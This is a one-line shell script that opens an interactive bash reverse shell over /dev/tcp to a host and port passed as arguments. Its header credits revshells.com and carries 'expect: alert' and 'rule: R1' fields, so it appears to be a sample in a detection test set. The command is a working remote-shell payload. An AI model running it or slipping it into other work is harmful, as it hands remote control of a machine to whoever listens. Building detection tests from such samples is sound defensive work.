#!/bin/sh
# @file bash-dev-tcp.sh
# @brief An interactive bash with a TCP connection as its three standard descriptors.
# @author Santiago Caicedo
#
# source: revshells.com, Bash -i
# mode: reverse-tcp
# needs: bash
# expect: alert
# rule: R1
# severity: critical

exec bash -c "bash -i >& /dev/tcp/$1/$2 0>&1"
